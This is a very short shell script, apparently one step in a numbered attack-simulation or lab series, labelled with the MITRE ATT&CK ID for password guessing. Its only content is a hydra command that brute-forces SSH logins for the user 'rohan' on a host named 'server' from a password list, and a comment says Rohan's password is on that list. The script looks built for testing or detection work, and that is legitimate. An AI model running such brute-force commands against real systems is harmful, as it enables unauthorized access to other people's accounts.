# Attack 2: Password guessing (T1110.001)
# Tries a list of common passwords on SSH, four at a time. Rohan uses one of them.
set -x
hydra -I -t 4 -l rohan -P passwords.txt ssh://server
